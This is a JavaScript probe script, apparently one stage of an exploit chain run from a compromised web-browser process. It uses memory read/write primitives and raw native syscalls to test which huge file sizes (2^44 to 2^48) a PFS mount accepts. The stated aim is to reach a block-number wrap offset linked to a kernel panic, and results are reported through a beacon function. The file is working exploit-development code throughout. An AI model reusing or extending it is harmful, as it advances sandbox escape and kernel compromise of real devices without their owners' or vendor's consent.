// probe559 — PFS/DPFS2 size ladder (safe; no edge read/write).
//
// statfs/fstatfs are cap-0x2ab EPERM, so the mount/bsize must be inferred.
// probe557 showed a pwrite at 2^44−1 survives, so the block size is not
// necessarily 4 KiB. This probe asks which file sizes the mount accepts:
//   ftruncate 2^44, 2^45, 2^46, 2^47, 2^48; lseek(SEEK_END) after each.
// The max accepted size tells us whether the 16 KiB (2^46) or 64 KiB (2^48)
// lbn=0xffffffff wrap offset is reachable via i_size. No read/write at the
// edge, so no panic. The file is a throwaway; unlink at the end.
const P559_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  ftruncate: 0x1e0,
  lseek: 0x1de,
};
const P559_PATH_ABS = '/user/system/webkit/webbrowser/p5_559';
const P559_PATH_REL = 'user/system/webkit/webbrowser/p5_559';
const P559_SIZES = [0x100000000000, 0x200000000000, 0x400000000000, 0x800000000000, 0x1000000000000];

let p559_abs = 0;
let p559_rel = 0;
let p559_fd = -1;
let p559_path = 0;

function p559_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p559_abs = malloc(0x80);
  p559_rel = malloc(0x80);
  p559_str(p559_abs, P559_PATH_ABS);
  p559_str(p559_rel, P559_PATH_REL);
  globalThis.POC_ROUNDS = P559_SIZES.length + 1; // open + one round per size
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P559_SYS.open, [p559_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P559_SYS.open, [p559_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  const idx = R - 1;
  if (idx >= 0 && idx < P559_SIZES.length) {
    if (p559_fd < 0) return [ER];
    const calls = [
      S(P559_SYS.ftruncate, [p559_fd, P559_SIZES[idx]], 'trunc_' + idx),
      S(P559_SYS.lseek, [p559_fd, 0, 2], 'lseek_' + idx),
      ER,
    ];
    // The last size round also cleans up.
    if (idx === P559_SIZES.length - 1) {
      calls.push(S(P559_SYS.close, [p559_fd], 'close'));
      calls.push(S(P559_SYS.unlink, [p559_path], 'unlink'));
    }
    return calls;
  }
  return [ER];
}

function p559_num(x) {
  if (x === null || x === undefined) return -2;
  if (typeof x === 'number') return x;
  return Number(BigInt.asIntN(64, x));
}
function p559_hexnum(x) {
  const v = p559_num(x);
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}
function p559_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p559e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p559_num(v[1]);
    const r = p559_num(v[2]);
    if (a >= 0) { p559_fd = a; p559_path = p559_abs; }
    else if (r >= 0) { p559_fd = r; p559_path = p559_rel; }
    else { p559_fd = -1; p559_path = 0; }
    beacon('P559O', `abs=${a}|rel=${r}|use=${p559_fd}|errno=${p559_errno(v[3])}`);
    return false;
  }
  const idx = R - 1;
  if (idx >= 0 && idx < P559_SIZES.length) {
    if (p559_fd < 0) { beacon('P559', `idx=${idx}|nofd`); return false; }
    const tail = idx === P559_SIZES.length - 1;
    const extra = tail ? `|close=${p559_num(v[4])}|unlink=${p559_num(v[5])}` : '';
    beacon(
      'P559',
      `idx=${idx}|want=${p559_hexnum(P559_SIZES[idx])}|trunc=${p559_num(v[1])}` +
        `|lseek=${p559_hexnum(v[2])}|errno=${p559_errno(v[3])}${extra}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
